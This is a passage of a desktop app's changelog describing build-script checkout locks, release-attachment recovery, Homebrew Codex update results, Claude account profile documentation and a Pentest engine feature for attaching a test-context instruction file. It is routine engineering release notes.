    - no `SHVIA_MANIFEST_RUN_ID` by hand;
    - no hand generation to finish a refused build;
    - run from a window where `node`'s parent is `$PID`.
- **`.continue/20261209-p1-windows-checkout-lock.md`:** this round's request, response and batch steps. The five
  scenarios and the remaining risks are unchanged.
- **Unchanged:** `build-local.ps1`, `scripts/checkout-lock.mjs`, `scripts/release-manifest.mjs` and the lock's rules.
- **Version 1.47.6:** 1.47.5 is held by the draft #310.

## 1.47.5 - The Claude accounts header names where the registry lives, what the seed does, and every caller of `resolver()`

Documentation only; no behavior changes. It finishes three points from the review of #306 that were still in the
header of `src-tauri/src/contas_claude.rs` after #308:
- **Where the registry lives.** `contas-claude.json` is in the app's configuration directory (`arquivo()` uses
  `app_config_dir()`), not its data directory.
- **The seed, described by what it does, not by operating system.**
  - When `carregar()` has no registry to read (no configuration directory, no file, an unreadable file, or one that
    does not parse), `semente()` offers the default profile plus each of the two known profiles whose directory exists.
  - A valid registry is read as it is.
  - Keeping or removing the seed stays the owner's decision.
- **Every caller of `resolver()`:**
  - the turn;
  - the model list, the Usage read, the login status query, the login and the subscription token terminal;
  - the `settings.json` destination in `cli_config.rs`, which resolves the registry's selected ID and writes a
    credential-only profile's file to the shared `~/.claude`.

The header also says that the token terminal clears the environment before `aplicar()` adds the profile's variable.
A credential-only profile therefore runs there on the shared configuration.

Version: 1.47.5, because #309 (pinning the Pentest engine) published 1.47.4 while this delivery was being prepared.

## 1.47.4 - Pin the Pentest engine at 1.2.60, so a resume note reaches the agent on its first resumed turn

A resume note (1.47.0) went to engine 1.2.58, where a headless run read it only when the root agent drained its
messages, and a completed run never read it. That engine also replaced `run.json` `instruction` with the note. The
fork fixed both in 1.2.59 (fork #68), and 1.2.60 (fork #69) adds the local viewer's frame protection from upstream
v1.8.0. Release `shvia-v1.2.60` carries both; 1.2.59 has no Release of its own.

- **`pentest-engine.json`** moves from 1.2.58 to 1.2.60. The floor (`PENTEST_MINIMO`) does not move.
- **The consent's resume line** (`pentest/context.rs`) now says the main agent gets the note on the first turn of the
  resume, also on a run that had already finished. The start line is unchanged.
- **Docs:**
  - `docs/PENTEST/authorization.md`, "Resume": 1.2.60's behavior, with 1.2.58's kept as measured history;
  - ADR-055, "Amendment, 1.47.4";
  - `docs/funcionalidades.md`, the engine pin lines in `docs/PENTEST/activity.md` and `auto-resume.md`;
  - `.continue/estado-atual.md`.
- **Version 1.47.4:** 1.47.3 is held by the draft #308.

| Asset | Bytes | sha256 |
|---|---|---|
| `pentest-aarch64-apple-darwin` | 95,449,408 | `37d131fc…b116` |
| `pentest-x86_64-unknown-linux-gnu` | 118,905,080 | `0c0add53…3fe2` |

- **Where the binaries come from.** The Mac binary was built on the owner's Mac from the tag with the fork's
  `scripts/build-pentest-local.sh --upload`: twice, the fork's `Pentest binaries` workflow got no hosted macOS arm64
  runner. The Linux binary is that workflow's build of the same tag, checked inside the job with `--fork-version`, and
  attached by hand from the run's artifacts. It is about 11 MB larger than 1.2.58's, which was built on another Linux.
- **Checked:** each digest and size on the file downloaded back from the Release. The Mac file answered
  `--fork-version` 1.2.60 with an empty environment. Both lines are in the Release's `SHA256SUMS`.
- **Not measured:**
  - a real resume with a note on the packaged binary;
  - the Linux binary run on a Linux computer;
  - `cargo test`, which on a Mac needs the staged engine, and the macOS and Windows CI jobs.

## 1.47.3 - The turn's account comment in `sessao.rs` covers both account variables

Documentation only; no behavior changes. Next to the `contas_claude::resolver()` and `aplicar()` calls in
`src-tauri/src/code_bridge/sessao.rs`, the comment on `accountId` was in Portuguese and said the resolver turns the ID
"into `CLAUDE_CONFIG_DIR`", which has been incomplete since profiles record their variable (1.4.28).

It now says, in English, that:
- the page sends only the ID;
- the registry decides each profile's variable and directory, either `CLAUDE_CONFIG_DIR` (the whole configuration
  home) or `CLAUDE_SECURESTORAGE_CONFIG_DIR` (the credentials only, with the configuration shared);
- `aplicar()` sets that one variable on this child, and the default sets none;
- an unknown ID (`conta_desconhecida`) or a profile whose directory is gone (`conta_indisponivel`) is refused, with no
  fallback.

The record is in `.continue/contas-claude-macos.md`.

## 1.47.2 - Update rustls to 0.23.48 and keep the ring provider, with its new deprecation allowed where it is installed

Dependabot's #286 moved `rustls` from 0.23.46 to 0.23.48, and CI refused it: 0.23.48 deprecates
`rustls::crypto::ring::default_provider` because ring has no post-quantum key exchange, and clippy runs with
`-D warnings`. The four places that install the process's TLS provider (the signature server, the pentest engine
download, the pentest sync and the resume owner check) keep ring and allow that one deprecation, each with a
comment saying why. Moving the app to `aws-lc-rs`, which builds C and assembly on every target, is a separate
decision. No behavior change: the same provider, the same cipher suites.

## 1.47.1 - The Claude accounts module header says how the chosen profile reaches the child process

Documentation only; no behavior changes. The header of `src-tauri/src/contas_claude.rs` still said the module
implemented only `CLAUDE_CONFIG_DIR` and that `aplicar()` could express only one of the two separations. That has
been false since `var` was added (1.4.28).

- **The path from the registry to the child, in three steps:**
  - the registry entry carries `var`, and an entry without it reads as `CLAUDE_CONFIG_DIR`, while an unknown value
    drops the entry;
  - `resolver()` turns the page's ID into the profile's variable and directory, with no fallback;
  - `aplicar()` sets that one variable on that one `Command`.
- **The two variables:**
  - `CLAUDE_CONFIG_DIR` selects the whole configuration home;
  - `CLAUDE_SECURESTORAGE_CONFIG_DIR` separates only the credentials, and the configuration stays shared.
- **What `aplicar()` does not do:**
  - it removes nothing, so a `CLAUDE_*` variable the app was launched with reaches the turn, the model list, the
    Usage read and the login;
  - the subscription token terminal clears the environment first;
  - the Usage read of a credential-only profile gets its own cache home.
- **Where the `semente()` decision stays:** the open decision in `.continue/contas-claude-macos.md`, which now
  records this delivery and marks the header item done. The WEB `claude_accounts_empty` copy stays in its own
  front.

## 1.47.0 - A Pentest run takes a test context: an instruction file attached through the Desktop's own picker

A Quick start sent only the grant, so the agent knew nothing about a test account, a focus or what to leave alone. The
owner was running the engine by hand with `--instruction-file` to get around it. Now the person attaches the file in the
app, and the engine receives it the same way. Decision in ADR-055; contract and measurement in
`docs/PENTEST/authorization.md`, "Test context".

- **New bridge calls** (account proof, off the UI thread):
  - `attachPentestContext()` opens a native picker (Markdown or text) and checks the file: regular, not a symbolic link
    (also refused at the open with `O_NOFOLLOW`), UTF-8, not blank, at most 64 KiB. The source's permissions are not
    checked. The page gets `{attached, contextId, name, bytes}`, never the text or the path.
  - `removePentestContext(contextId)` drops one.
  - `startPentest` and `resumePentest` take an optional `contextId`. The id serves one spawn of the same window, account
    and origin. Unused attachments are forgotten when their window closes or the app ends; at most eight wait.
  - `recursos.pentestContext: 65536` tells the page it can offer this, and the limit.
- **What the engine gets.** After the consent and every other check, the text is written once to
  `<run>/context/start-<uuid>.md` (or `resume-<uuid>.md`), 0600 in a 0700 folder, created exclusively, and the engine
  is started with `--instruction-file <copy>`. The text is never an argument, and the app writes it nowhere else: not
  `runtime.log`, a notification, the recovery descriptor, the outgoing record or a sync payload.
- **The consent** names the file and its size, never the text. It says the text goes to the agent and the model's
  provider, stays in the test's record on this computer, may be quoted in findings, and does not widen the scope, and
  that a login must be a test account. A resume note's line also says when the engine delivers it.
- **Unchanged:** a resume without a note; a retest, which ignores a `contextId`; an automatic resume, which never carries
  a note; the engine pin (1.2.58 already accepts `--instruction-file` with `--web-authorization` and `--resume`).
- **Measured** on the engine source of 1.2.58 with only the authorization fetch replaced, a local scripted model (no paid
  call), the real sandbox and network guard, and two disposable targets, using the invented marker `SENHA-DE-TESTE-123`:
  - The marker is in the engine's run record (`run.json`, `coverage.json`, `agents.json`, `agents.db`), in the local
    viewer, and in the model provider's requests.
  - It is not in `runtime.log`, `strix.log`, the Markdown report, `result.json`, SARIF, the `history` and
    `report-export` outputs the sync sends, the activity feed or the PDF.
  - An instruction naming an unapproved host did not open the network to it.
  - The controlled (v2) profile keeps the instruction.
  - A resume without a note keeps the original. A resume note waits in the root agent's queue until a tool drains it,
    and the engine overwrites `run.json` `instruction` with it. Both are engine behaviors, documented, not changed here.
- **Tests** (3, in `pentest/context.rs`): the copy is 0600 in 0700 with the same bytes; argv carries the path and never
  the text, and no scope flag; the consent lines carry name and size only; the file checks (64 KiB exactly accepted,
  one byte more refused, blank, non-UTF-8, symbolic link, folder, a control character in the name); the id bound to
  window, account and origin, used once, forgotten with its window. Each of copy mode, text in argv and the window
  binding was reverted once to see its test fail.
- **Docs:** `docs/PENTEST/authorization.md` (contract for SHVIA-WEB, measurement table, warnings, no message to a
  running engine), ADR-055, `docs/funcionalidades.md`, `.continue/estado-atual.md`.

## 1.46.31 - build-local.ps1 takes the checkout lock before it changes the checkout, and its manifest generation works under it

**Validation pending.** Static review only: no build, test, PowerShell run, installer or Desktop. The scenarios are in
`.continue/20261209-p1-windows-checkout-lock.md`.

`build-local.sh` takes the checkout lock (`scripts/checkout-lock.mjs`) before `git pull` and holds it to the end
(1.46.22). `build-local.ps1` did not. Only its D9 step took the lock, inside `release-manifest.mjs`, for the generation
alone. So two Windows runs on one checkout, or a run and a hand generation, could sync Git, run `npm ci`, sync the
version, delete the bundle and stage anna under each other. That was P1's remaining gap.

- **`build-local.ps1`.**
  - New `Enter-CheckoutLock` runs `node scripts/checkout-lock.mjs acquire --mode build` with a run id of its own and
    `--pid $PID`. It is called right before the git sync, the first step that changes the checkout. A refusal stops
    the run there: `checkout-lock.mjs` prints who holds the lock and what to do, and the script adds a line when the
    holder is this same PowerShell window. Nothing was synced, installed or removed.
  - The rest of the script runs in a `try` whose `finally` calls new `Exit-CheckoutLock`. That function runs
    `release` with the same run id and pid, so only this run's lock is removed. It never throws, so the build's own
    error is the one that surfaces.
  - The D9 call sets `SHVIA_MANIFEST_RUN_ID` to the run id for that call only, and restores it after. The generator
    is the script's child, so `release-manifest.mjs` recognises its parent's lock (`heldByParent`), and neither takes
    nor releases it.
  - No `--marker`: the owner is the PowerShell session, whose command line need not name the script. With a `ps` on
    PATH, a marker test could judge a live run's lock left behind.
- **Unchanged:**
  - `build-local.sh`;
  - `scripts/checkout-lock.mjs` and `scripts/release-manifest.mjs`;
  - the hand generation, which still takes the lock itself.
- **Docs:**
  - `docs/build.md`, "Since 1.46.31 `build-local.ps1` takes the lock too";
  - the header of `.continue/estado-atual.md` now describes 1.46.31, with a summary of 1.46.6 to 1.46.31. At 1.46.5
    it was 26 patches behind, past `prova:doc`'s tolerance of 25.

Checked statically:
- `git diff --check`;
- a structural check of the script that does not run it: braces, parentheses and brackets balance outside strings and
  comments;
- every function defined before its first call.

`npm run prova:ps1` needs `pwsh`, which this machine lacks (NOT MEASURED); CI runs it.

## 1.46.30 - A pre-1.8.2 runner's Homebrew "updated" with an incomplete final version is recorded as inconclusive, with no "Codex atualizado" notice

**Functional validation pending.** Static review only: no test, Homebrew, Codex, build or app. The scenarios are in
`.continue/20261209-n5-homebrew-post-update-version.md`, "Round 4" (31 to 44).

Runners before 1.8.2 answered `atualizado` on the Homebrew path whenever `novo`, read as `digits.digits`, compared
higher. So `{"resultado":"atualizado","atual":"0.171.0","novo":"0.172","metodo":"brew-cask"}`, or with `novo`
`0.172.0-preview`, made the app tell «Codex atualizado» and record that unfinished version as `obtida`. The line carries
no Homebrew exit code. 1.46.29 handled an incomplete first reading, but not an incomplete final one.

- **`codex_em_dia.rs`.** The 1.46.28 old-runner rule (`brew_sem_confirmacao_de_runner_antigo`) also takes a `brew` or
  `brew-cask` `atualizado` whose `novo` is not a full `X.Y.Z` (`versao_completa`), from a runner older than 1.8.2. It
  becomes `inconclusivo`, reused as is:
  - `instalada` is kept, and there is no `obtida`;
  - nothing is told, and `avisos` is not cleared;
  - it is not `falhou`, since the line has no exit code.
- **Unchanged:**
  - `0.171.0` → `0.172.0` stays `atualizado`, with its notice;
  - #301's `em_dia` rule;
  - every runner 1.8.2 and 1.8.3 line;
  - the npm and unmanaged paths;
  - the cadence.

  No new version read, no other upgrade, and the runner is not touched (1.8.3).
- **Formatting.** `brew_sem_leitura_inicial_completa`'s condition (1.46.29) is wrapped as rustfmt asks. The 1.46.29
  check missed it.
- **Docs:** ADR-051, "Amendment, 1.46.30"; `docs/funcionalidades.md`.

Checked statically:
- `rustfmt --check` on `codex_em_dia.rs`: no deviation absent from master's copy, compared line by line;
- `git diff --check`;
- the read-only rulers.

## 1.46.29 - A Homebrew pass states the Codex as the same, newer or older only with two valid readings: an incomplete first one makes the comparison inconclusive

**Functional validation pending.** Static review only: no test, Homebrew, Codex, build or app. The scenarios are in
`.continue/20261209-n5-homebrew-post-update-version.md`, "Round 3" (17 on).

Before `brew upgrade`, `codex --version` can answer `0.171`, or `0.171.0-preview`. The runner's reading keeps any
`digits.digits` answer, and `maisNova` reads both as 0.171.0. So `0.171` → `0.171.0` with exit 0 was `em_dia`, and
`0.171.0-preview` → `0.172.0` was `atualizado`, though neither had two versions to compare.

- **Runner 1.8.3 (`codex-runner/atualizar.mjs`), cask and formula.**
  - `atualizado` needs both readings valid (`versaoValida`, `X.Y.Z`).
  - With exit 0, an incomplete first reading and a valid one after answer **`comparacao_inconclusiva`**, with `novo`.
  - A later reading that is not valid is still `versao_nao_confirmada`.
  - An exit that is not 0 with no proven advance is still `falhou`.
  - Two valid readings, `sem_codex` and the npm path are unchanged, and there is still one `brew upgrade`.
- **App (`src-tauri/src/code_bridge/codex_em_dia.rs`).**
  - `comparacao_inconclusiva` is a known result. `obtida` keeps the version after; `instalada` keeps the first reading
    as it came.
  - Nothing is told: no reading failed, and there is nothing to act on.
  - New `brew_sem_leitura_inicial_completa` reads an older runner's Homebrew `em_dia`, `atualizado` or `versao_recuou`
    with an incomplete `atual` the same way. It runs after the 1.46.28 old-runner rule, which keeps a pre-1.8.2
    `em_dia` as `inconclusivo`.
- **Unchanged:** the cadence, the deduplication, the reading of old records and the npm flow.
- **Docs:** ADR-051, "Amendment, 1.46.29 (runner 1.8.3)"; `docs/funcionalidades.md`; `codex-runner/README.md`.

Checked statically:
- `node --check` on the runner module;
- `rustfmt --check` on `codex_em_dia.rs`, which adds no deviation to master's copy;
- `git diff --check`;
- the read-only rulers.

## 1.46.28 - A Homebrew "up to date" from a codex-runner older than 1.8.2 is recorded as inconclusive: that runner did not confirm whether the version changed

**Functional validation pending.** Static review only: no test, Homebrew, Codex, build or app. The scenarios are in
`.continue/20261209-n5-homebrew-post-update-version.md`, "Round 2".

1.46.27 (#300) made runner 1.8.2 answer `em_dia` through Homebrew only after it read the same valid version again.
Runners 1.8.0 and 1.8.1 send that same line (`{"resultado":"em_dia","atual":…,"metodo":"brew"|"brew-cask"}`) in three
cases:
- the version stayed the same;
- the version could not be read after `brew upgrade`;
- the version went back.

The line carries no `novo` that could tell them apart. The app still recorded it as up to date. An updated app can meet
such a runner, because runners are not replaced while `SHVIA_RUNNERS_AUTO` is off, or when the replacement failed.

- **`codex_em_dia.rs`:**
  - new `CODEX_CONFIRMA_BREW_DESDE` (1.8.2);
  - new `brew_sem_confirmacao_de_runner_antigo`, applied to the line in `passar_pelo_codex`, with the version of the
    runner the pass asked. From an older runner a Homebrew `em_dia` becomes **`inconclusivo`**;
  - `inconclusivo` is a known result in `RESULTADOS`, so `ultima_tentativa.resultado` says it, with `metodo` and
    `instalada`.
- **Nothing is told:** the only thing known is that the old runner did not confirm whether the version changed.
  `avisos` is unchanged.
- **Unchanged:**
  - the `em_dia` of runner 1.8.2 or later;
  - every other result;
  - the npm and unmanaged paths, including the 1.46.9 reading of an old runner's npm `em_dia`;
  - one attempt per pass;
  - the 20-hour cadence, the deduplication and the reading of old records.

  The runner itself is not changed (still 1.8.2).
- **Docs:** ADR-051, "Amendment, 1.46.28"; `docs/funcionalidades.md`.

Checked statically:
- `rustfmt --check` on `codex_em_dia.rs`, identical to master's copy;
- `git diff --check`;
- the read-only rulers.

## 1.46.27 - The Codex is recorded as up to date after a Homebrew upgrade only when the same version is confirmed: an unknown or older version afterwards has its own result

**Functional validation pending.** Static review only: no test, Homebrew, npm, Codex, build or app. The scenarios are in
`.continue/20261209-n5-homebrew-post-update-version.md`.

On the Homebrew path (cask and formula), `atualizarCodex` (`codex-runner/atualizar.mjs`) returned `em_dia` whenever
`brew upgrade` exited 0 and the version did not go up. A `codex --version` that then failed, gave no valid version, or gave
an older one was recorded as a current Codex and told nothing. That was N5's remaining gap.

- **Runner 1.8.2.** After the one `brew upgrade`, the version read again decides:
  - a valid newer version is `atualizado`, with `atual` and `novo`;
  - with exit 0, the same valid version is `em_dia`, no valid version is **`versao_nao_confirmada`**, and a valid older
    one is **`versao_recuou`**, with `novo`;
  - with any other exit, it is `falhou`, as before.

  "Valid" is `X.Y.Z` (`versaoValida`, since 1.46.9). The npm and unmanaged paths are unchanged.
- **App (`src-tauri/src/code_bridge/codex_em_dia.rs`).**
  - **Record:** both results are known results, so `ultima_tentativa.resultado` says which. `obtida` keeps the older
    version of a `versao_recuou`.
  - **Notices:** each is told once per case, in Portuguese, pointing to `codex --version`. The keys are
    `nao_confirmada:<before>` and `recuou:<older>`.
  - **Neither** is up to date or updated, and neither clears `avisos`.
- **Compatibility:** an app before 1.46.27 records them as `resposta_invalida` and tells nothing.
- **Unchanged:** the cadence, the deduplication, the reading of older records, and keeping the package manager's
  output out of the record.
- **Docs:** ADR-051, "Amendment, 1.46.27 (runner 1.8.2)"; `docs/funcionalidades.md`; `codex-runner/README.md`.

Checked statically:
- `node --check` on the runner module;
- `rustfmt --check` on `codex_em_dia.rs`, against master's copy;
- `git diff --check`;
- the read-only rulers;
- the existing Homebrew tests of `atualizar.test.mjs`, read, still hold.

## 1.46.26 - An existing blank ultimas-pastas.json is left byte for byte: the dialogs' writer stops before the atomic write instead of starting a map

**Functional validation pending.** Static review only: no build, test, simulator or app. The scenarios are in
`.continue/20261209-j5-last-dialog-folder.md`, "Round 2".

1.46.25 (#298) took an existing blank file for a missing one. Its entry above says so: "A missing or blank file starts
a map". A file of zero bytes, only spaces, tabs or line breaks, a lone UTF-8 BOM, or a BOM followed by blanks was
replaced by a new map with one key. The owner's rule is to keep an existing file that holds no map as it is.

- **`gravar_no_mapa` (`src-tauri/src/code_bridge/dialogos.rs`):**
  - `Leitura::Ausente` still starts a map with the first valid choice;
  - a valid object (`{}` included, BOM or not) still gets the one key and keeps the others;
  - `Leitura::Vazio` now returns before the insert, the serialization and `gravar_atomico`. The file is not touched
    and no temporary is created. A failure is one line on stderr ("blank file; left as it is"), and the dialog's
    answer is unchanged.
- **Every dialog opens at the system's default while the file holds no valid map.** `ultima_pasta` already answered
  `None` for a blank file.
- **Unchanged:**
  - the lock;
  - the shared reader `ler`, whose `Vazio` already covers the four blank shapes;
  - the fence's own contract for a blank list;
  - the moments of the four callers: `arquivos` after the success reply, `salvar` after the write (`saveFile` and the
    pentest PDF), and `pasta`'s parent before the authorization.
- **Docs:** ADR-027, "Two windows, one file", now says a blank file is left as it was.

Checked statically:
- the branches and the callers;
- `git diff --check`;
- a parse-only `rustfmt`;
- the read-only rulers.

## 1.46.25 - The native dialogs remember each purpose's last folder when two windows use them at once: one lock, an atomic replace, and the other keys kept

**Functional validation pending.** Implementation and review by reading only: no build, test, simulator or app. The
scenarios are in `.continue/20261209-j5-last-dialog-folder.md`.

`grava_ultima_pasta` (`src-tauri/src/code_bridge/dialogos.rs`) read `ultimas-pastas.json`, changed one key and wrote
the whole map back with `std::fs::write`, with no lock. Attaching a file in window A and saving one in window B at
almost the same moment made both read the same map. The second write dropped the key the first had just written, so
the next attachment opened at the old folder. A file that could not be parsed was taken for an empty map and
overwritten, losing every other key, and the truncating write could leave a blank or half-written file.

- **`gravar_no_mapa` (new) holds a process-wide lock** (`ULTIMAS_PASTAS`, separate from the fence's) around the read,
  the change of one key and the write.
- **The file is replaced atomically** with the fence's `gravar_atomico`, and read with its `ler`. Both are reused from
  `cerca/persistencia.rs`, now `pub(super)` for this.
- **The format is unchanged.** Every other key is kept, unknown ones included.
- **A missing or blank file starts a map. A malformed, non-object or unreadable file, or one that cannot be replaced,
  is left as it was.** A failure is one line on stderr and never changes the dialog's answer.
- **When each key is written is unchanged:**
  - `arquivos` after the success reply, and not on a cancel or an expiry;
  - `salvar` after the file is written, the pentest PDF included;
  - `pasta`, the parent, before the authorization.
- **A removed or unmounted folder still opens the dialog at the system's default.** `ultima_pasta` reads with the same
  `ler`, so a UTF-8 BOM no longer hides the map.
- **Docs:** ADR-027, "Two windows, one file (1.46.25, J5)".

Checked statically:
- `git diff --check`;
- a parse-only `rustfmt`;
- the version carriers (`sync-version --verificar`);
- the four callers, read.

## 1.46.24 - The build starts again: the Tauri npm pair goes back to the crate's 2.12, and CI fails when the two diverge

Dependabot's npm group (#285, merged on 07/12/2026) moved `@tauri-apps/api` and `@tauri-apps/cli` to 2.13.0, while the
`tauri` crate stayed at 2.12.7. `tauri build` refuses mismatched minors ("Found version mismatched Tauri packages"),
so every platform's build stopped at its first step: seen on the Mac, and reproduced on Linux on a clean checkout of
`e090a22`. CI stayed green because nothing in it runs `tauri build`.

The crate cannot simply follow: `tauri` 2.13.0 needs gtk 0.19, and `tauri-plugin-dialog` 2.8.4 (through `rfd` 0.17)
still resolves gtk 0.18, so `cargo update -p tauri --precise 2.13.0` fails. Moving to 2.13 means moving the crate and
its plugins together, by hand.

- **`package.json` / `package-lock.json`:** `@tauri-apps/api` `~2.12.5` and `@tauri-apps/cli` `~2.12.6`, the versions
  the lockfile had before #285. Nothing else in the lockfile changes.
- **`.github/dependabot.yml`:** the npm group no longer moves the minor of `@tauri-apps/api` and `@tauri-apps/cli`,
  and the cargo group no longer moves the minor of `tauri`. Patches still come. The minor moves in one PR, with the
  crate and its plugins.
- **`npm run prova:tauri-par` (new, in CI):** reads both lockfiles and fails when `@tauri-apps/api` and the `tauri`
  crate differ in major.minor. It passes here and fails on `e090a22`'s lockfile.

Checked: on Linux, with this branch's lockfiles, `tauri build` passes the version check and goes on to its
`beforeBuildCommand`; on `e090a22` it aborts with the same message as the Mac. `prova:dependabot`, `prova:bump`
and `prova:doc` pass. No full build, bundle or publish was run here.

## 1.46.23 - The hand generation of release.json takes the checkout lock too, and the lock has one implementation for bash and Node

**Functional validation pending.** Implementation and review by reading only: no build, real generator, suite,
simulator, scp, SSH or upload. Scenarios 62 to 69 of `.continue/20261207-p1-publish-impact-preview.md` are for the
test batch.

1.46.22's `release-manifest.mjs` only looked for another holder of the lock, and never took it. So `npm run
release:manifest` could find the checkout free and start rewriting `release.json` and the generation receipt, and a
`build-local.sh --publish` started meanwhile took the lock under it. Two hand generations never excluded each other.
The lock rules were also written twice (bash and Node), and the bash side had two weak points:
- an owner file that failed to be written left a lock that ran unprotected;
- a run's release removed a lock with no owner file, which could be another run's.

- **One implementation: `scripts/checkout-lock.mjs` (new).** `build-local.sh` calls `acquire` and `release` with its
  run id and its shell's pid. `release-manifest.mjs` imports it. The bash functions `veredito_da_trava` and the lock
  loop are gone.
- **The hand generation takes the lock** (mode `release-manifest`) before touching anything, and releases it on exit,
  Ctrl-C, `kill` or a closed terminal. Whoever starts first keeps the checkout until it ends. Two hand generations
  exclude each other. The refused side writes nothing: `build-local.sh` exits 2, the generation exits 1.
- **The D9 generation runs under its parent's lock.** The owner is the run of `SHVIA_MANIFEST_RUN_ID`, and its pid is
  the generator's parent pid. It neither takes nor releases the lock. Passing that run id from elsewhere does not get
  past the lock.
- **An atomic owner, or no lock.** The owner is written to a temporary file in the lock, renamed into place and read
  back. On any failure the lock just created is removed and the run stops.
- **A fresh lock without a readable, complete owner** (pid, host, run id) counts as held for a minute, then as left
  behind. 1.46.22's `key=value` owners are still read.
- **Release only by the owner.** The lock is removed only when its owner names the releasing run id and pid. It is
  moved aside first, and a lock found replaced by another run's is left as it is.
- **Kept:**
  - an interrupted run's lock is cleared by the next run, and another host's lock is refused with the `rm -rf` to run;
  - the per-run staging, the receipts, the `.sha256` files, the pending attachments and the earlier rounds'
    protections;
  - `build-local.ps1`, the Linux distribution and the publish policy are unchanged.

## 1.46.22 - One build-local.sh run per checkout: a lock for the whole run, and a staging directory of each run's own

**Functional validation pending.** Implementation and review by reading only: no build, suite, simulator, scp, SSH or
upload, and `build-local.sh` could not even be syntax-checked here (see the record). Scenarios 56 to 61 of
`.continue/20261207-p1-publish-impact-preview.md` are for the test batch.

Two publishes started in the same checkout shared `src-tauri/target/publish-stage`. `stageForPublish` empties that
folder before copying, so run B, preparing its files while run A paused before its `scp`, removed A's checked copies.
With the same version, B could put B's files where A's list pointed. They also shared the root `release.json`, the
generation receipt, the copy of the published manifest, the bundle and the checkout itself (`git pull`, `npm ci`,
`version:sync`).

- **One lock for the whole run.** `src-tauri/target/.build-local.lock` is taken with `mkdir` right after the options
  are read, before `git pull`. Its `owner` file holds the pid, host, run id, start and mode.
  - It is released by the `EXIT` trap, and `INT`, `TERM` and `HUP` now exit through it.
  - Every run takes it, publish or local build, since both rewrite the bundle, `release.json` and the receipts.
- **A second run is refused** with exit 2 before doing anything. The message names the holder (pid, run, mode, since)
  and says why the runs cannot overlap: wait, stop that run, or use another checkout.
- **An interrupted run never blocks for good.**
  - On the same host, a lock whose pid is gone or no longer runs `build-local` is cleared by the next run, after its
    owner is read again and the lock is moved aside. A lock without an owner file counts as left behind after a
    minute.
  - A lock from another host is never cleared automatically: the message gives the `rm -rf`.
  - The decision is a function of its own (`veredito_da_trava`), for the batch.
- **The staging is per run: `src-tauri/target/publish-stage/<run id>`.**
  - `--stage-publish` empties only it, a successful attachment removes only it, and a pending attachment keeps it.
  - An interrupted run's staged copies are never removed by the next run, which names them when it clears that lock.
- **One run id.** `MANIFEST_RUN_ID` is set once at the start. The lock owner, the generation receipt, the staging
  directory, the stage receipt and any pending-attachment folder all carry it. The D9 step no longer makes a second
  one.
- **`release-manifest.mjs` run by hand** (`npm run release:manifest`) refuses before touching `release.json` or the
  receipt while another live run holds the lock. `build-local.sh` passes its run id, so its own call passes.
- **Unchanged:**
  - the installer and `.sha256` byte checks, and the receipts' binding to the run and manifest;
  - `PUBLICADOS`, the pending-attachment record and recovery (never overwriting), and #292's final confirmation;
  - the reading of older records;
  - a single run's publish flow;
  - the Linux distribution policy, the pacman indexes and the per-platform publish decisions.

## 1.46.21 - Confirm each .sha256 file of a pending attachment by its own bytes as sent, recorded in a stage receipt of the run

**Functional validation pending.** Implementation and static review only: no build, suite, simulator, scp or upload,
and neither script was run. Scenarios 51 to 55 of `.continue/20261207-p1-publish-impact-preview.md` are for the test
batch.

The publish accepts a `.sha256` file with LF, CRLF or other spacing and sends its bytes as they are; what it checks is
the installer's hash written inside (`sidecarAgrees`, the #290 flow). 1.46.20's `--record` rebuilt the reference of
each `.sha256` as `<sha256>  <name>` plus LF. A valid CRLF copy therefore got another size and sha256. It was recorded
`incomplete` and removed, and the recovery reported it NOT KEPT, though it was exactly what had been sent.

- **The stage receipt.** `publish-impact.mjs --stage-publish` measures each staged `.sha256` copy (size and sha256)
  before checking its content, so the bytes recorded are the bytes checked and the bytes the `scp` sends. After
  `release.json` is staged, it writes `.stage-receipt.json` in the stage directory, before the upload: the size and
  sha256 of every checked copy, bound to the run id and the manifest's sha256.
  - It is not in the upload list, so it is never sent or attached.
  - A receipt that cannot be written is a warning: the upload goes on, and a pending attachment of that run will say
    its `.sha256` files cannot be confirmed.
- **`attach-pending.mjs --record`** takes the `.sha256` references from that receipt, and only when it names this run
  and the manifest the generation receipt proves.
  - Otherwise `reference_limits` says why (missing, unreadable, another run, another manifest), and those files are
    `kept-unreferenced`: UNVERIFIABLE in the recovery, never uploaded or confirmed.
  - No reference is rebuilt, or derived from a copy found later.
  - A `.sha256` that changes after the check no longer matches its reference: never sent, and pending.
- **`guarda_anexo_pendente`** passes `--stage-receipt`.
- **Unchanged:**
  - the formats the publish accepts and the bytes it sends;
  - the #290 check of the hash inside each `.sha256`;
  - #292's final confirmation, the `release.json` rule, and the items without a reference;
  - 1.46.19 records, whose `.sha256` hashes were measured on the kept copies.

## 1.46.20 - Record every file of a pending GitHub Release attachment, kept or not, and never let a missing one pass as done

**Functional validation pending.** Implementation and static review only: no build, suite, simulator or upload, and
neither script was run. Scenarios 45 to 50 of `.continue/20261207-p1-publish-impact-preview.md` are for the test batch.

When an attachment stayed pending, `guarda_anexo_pendente` moved and copied the files that went to the server, then
recorded in `pending.json` only those it managed to keep. A file whose copy failed was named once in that day's output
and then vanished. Days later the recovery confirmed the others and exited 0, with nothing saying a file was missing.
A copy that failed half way could also stay in the folder.

- **One step keeps and records: `scripts/attach-pending.mjs --record`.** It gets every path the publish sent
  (`PUBLICADOS`), the checked `release.json` and this run's generation receipt. It moves the checked copies out of
  `publish-stage`, copies the rest, and records each file in `pending.json` (`schema: 2`, `expected`):
  - **`kept`** when the copy matches its trusted reference in size and sha256;
  - **`incomplete`** when it does not (the copy is removed, never taken as valid);
  - **`missing`** when the copy failed, with the reason (any partial file is removed);
  - **`kept-unreferenced`** when no trusted reference exists. The copy's own size and sha256 are recorded and
    labelled as no proof of what was sent.
- **Where the references come from.** `release.json` counts only when its sha256 is the one in this run's receipt.
  From it come this platform's artifacts and the exact bytes of their `.sha256` files. The pacman database files have
  none. Any gap is listed in `reference_limits`.
- **Every case is recorded or listed.** A folder created with nothing kept still gets its record. A folder that
  cannot be created makes the publish list every file that went to the server and is not on the Release.
- **The recovery reads the expected list.**
  - A referenced file that is not here, or whose copy changed, is never sent. It is confirmed if the Release already
    has it with the recorded size and sha256. Otherwise it is **NOT KEPT**, with the size, sha256 and source to put it
    back; once put back, the next run sends it.
  - A file without a reference is **UNVERIFIABLE**: never uploaded or confirmed, since a same-named asset proves
    nothing, and left to a check by hand.
  - Either keeps the exit at 3, names the file, and keeps the folder with no hint to remove it.
- **1.46.19 records (`schema: 1`) are still read.** They list only the files kept that day. The recovery says that a
  name they omitted cannot be rebuilt from them, at the start and next to any advice to remove the folder.
- **Unchanged:**
